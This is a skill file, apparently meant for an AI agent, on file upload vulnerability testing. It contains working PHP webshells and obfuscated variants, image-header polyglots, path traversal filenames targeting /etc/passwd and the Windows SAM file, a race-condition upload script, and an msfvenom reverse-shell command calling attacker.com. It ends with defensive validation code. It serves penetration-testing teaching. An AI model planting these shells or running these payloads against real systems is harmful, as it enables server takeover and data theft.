---
name: file-upload-testing
description: Professional skills and methodology for file upload vulnerability testing
version: 1.0.0
---

# File Upload Vulnerability Testing

## Overview

File upload functionality is a common feature in web applications but presents multiple security risks. This skill provides methods for detecting, exploiting, and defending against file upload vulnerabilities.

## Vulnerability Types

### 1. No File Type Validation

**Front-end Only Validation:**
```javascript
// Can be bypassed
if (!file.name.endsWith('.jpg')) {
  alert('Only image uploads allowed');
}
```

### 2. File Content Not Validated

**Extension Check Only:**
```php
// Dangerous code
if (pathinfo($_FILES['file']['name'], PATHINFO_EXTENSION) == 'jpg') {
  move_uploaded_file($_FILES['file']['tmp_name'], 'uploads/' . $filename);
}
```

### 3. Path Traversal

**Unfiltered Filename:**
```
filename: ../../../etc/passwd
filename: ..\..\..\windows\system32\config\sam
```

### 4. Filename Overwrite

**Predictable Filenames:**
```
uploads/1.jpg
uploads/2.jpg
```

## Testing Methods

### 1. Basic Detection

**Testing Various File Types:**
- .php, .jsp, .asp, .aspx
- .php3, .php4, .php5, .phtml
- .jspx, .jspf
- .htaccess, .htpasswd

**Testing Double Extensions:**
```
shell.php.jpg
shell.jpg.php
```

**Testing Case Variations:**
```
shell.PHP
shell.PhP
```

### 2. Content-Type Bypass

**Modifying Content-Type:**
```
Content-Type: image/jpeg
# But file content is PHP code
```

**Magic Bytes:**
```php
// Add image header before PHP code
GIF89a<?php phpinfo(); ?>
```

### 3. Parser Vulnerabilities

**Apache Parser Vulnerability:**
```
shell.php.xxx  # Apache may parse as PHP
```

**IIS Parser Vulnerability:**
```
shell.asp;.jpg
shell.asp:.jpg
```

**Nginx Parser Vulnerability:**
```
shell.jpg%00.php
```

### 4. Race Condition

**Accessing File Immediately After Upload:**
```python
# Upload .php file, access it before it's deleted
import requests
import threading

def upload():
    files = {'file': ('shell.php', '<?php system($_GET["cmd"]); ?>')}
    requests.post('http://target.com/upload', files=files)

def access():
    time.sleep(0.1)
    requests.get('http://target.com/uploads/shell.php?cmd=id')

threading.Thread(target=upload).start()
threading.Thread(target=access).start()
```

## Exploitation Techniques

### PHP WebShell

**Basic WebShell:**
```php
<?php system($_GET['cmd']); ?>
```

**One-liner Backdoor:**
```php
<?php eval($_POST['a']); ?>
```

**Filter Bypass:**
```php
<?php
$_GET['cmd']($_POST['a']);
// Usage: ?cmd=system
```

### .htaccess Exploitation

**Upload .htaccess:**
```
AddType application/x-httpd-php .jpg
```

**Then upload shell.jpg (actually PHP code)**

### Image Shell

**GIF Image Shell:**
```php
GIF89a
<?php
phpinfo();
?>
```

**PNG Image Shell:**
```bash
# Use tool to embed PHP code into PNG
python3 png2php.py shell.php shell.png
```

### File Inclusion Combination

**If a File Inclusion Vulnerability Exists:**
```
# Upload an image containing PHP code
# Then execute via file inclusion
?file=uploads/shell.jpg
```

## Bypass Techniques

### Extension Bypass

**Double Extension:**
```
shell.php.jpg
shell.php;.jpg
shell.php%00.jpg
```

**Case Variations:**
```
shell.PHP
shell.PhP
```

**Special Characters:**
```
shell.php.
shell.php
shell.php%20
```

### Content-Type Bypass

**Modifying Request Headers:**
```
Content-Type: image/jpeg
Content-Type: image/png
Content-Type: image/gif
```

### Magic Bytes Bypass

**Adding File Headers:**
```php
// JPEG
\xFF\xD8\xFF\xE0<?php phpinfo(); ?>

// GIF
GIF89a<?php phpinfo(); ?>

// PNG
\x89\x50\x4E\x47<?php phpinfo(); ?>
```

### Code Obfuscation

**Using Short Tags:**
```php
<?= system($_GET['cmd']); ?>
```

**Using Variables:**
```php
<?php
$a='sys';
$b='tem';
$a.$b($_GET['cmd']);
```

## Tool Usage

### Burp Suite

1. Intercept file upload request
2. Modify filename and content
3. Test various bypass techniques

### Upload Bypass

```bash
# Test file upload with various techniques
python upload_bypass.py -u http://target.com/upload -f shell.php
```

### WebShell Generation

```bash
# Generate various WebShells
msfvenom -p php/meterpreter/reverse_tcp LHOST=attacker.com LPORT=4444 -f raw > shell.php
```

## Verification and Reporting

### Verification Steps

1. Confirm ability to upload malicious files
2. Verify file can be executed
3. Assess impact (command execution, data leakage, etc.)
4. Document complete POC

### Report Key Points

- Vulnerability location and upload functionality
- File types that can be uploaded and execution methods
- Complete exploitation steps and PoC
- Remediation recommendations (file type validation, content checking, secure storage, etc.)

## Defensive Measures

### Recommended Solutions

1. **File Type Whitelist**
   ```python
   ALLOWED_EXTENSIONS = {'jpg', 'png', 'gif'}
   ext = filename.rsplit('.', 1)[1].lower()
   if ext not in ALLOWED_EXTENSIONS:
       raise ValueError("File type not allowed")
   ```

2. **File Content Validation**
   ```python
   import magic
   file_type = magic.from_buffer(file_content, mime=True)
   if not file_type.startswith('image/'):
       raise ValueError("Invalid file content")
   ```

3. **Rename Files**
   ```python
   import uuid
   filename = str(uuid.uuid4()) + '.' + ext
   ```

4. **Isolated Storage**
   - Store files outside the web root directory
   - Proxy access through scripts
   - Disable execute permissions

5. **File Scanning**
   - Scan with antivirus software
   - Check file content
   - Remove executable permissions

6. **Size Limits**
   ```python
   MAX_SIZE = 5 * 1024 * 1024  # 5MB
   if file.size > MAX_SIZE:
       raise ValueError("File too large")
   ```

## Notes

- Only perform testing in authorized environments
- Avoid uploading malicious files to production environments
- Clean up promptly after testing
- Be aware of parser differences between servers
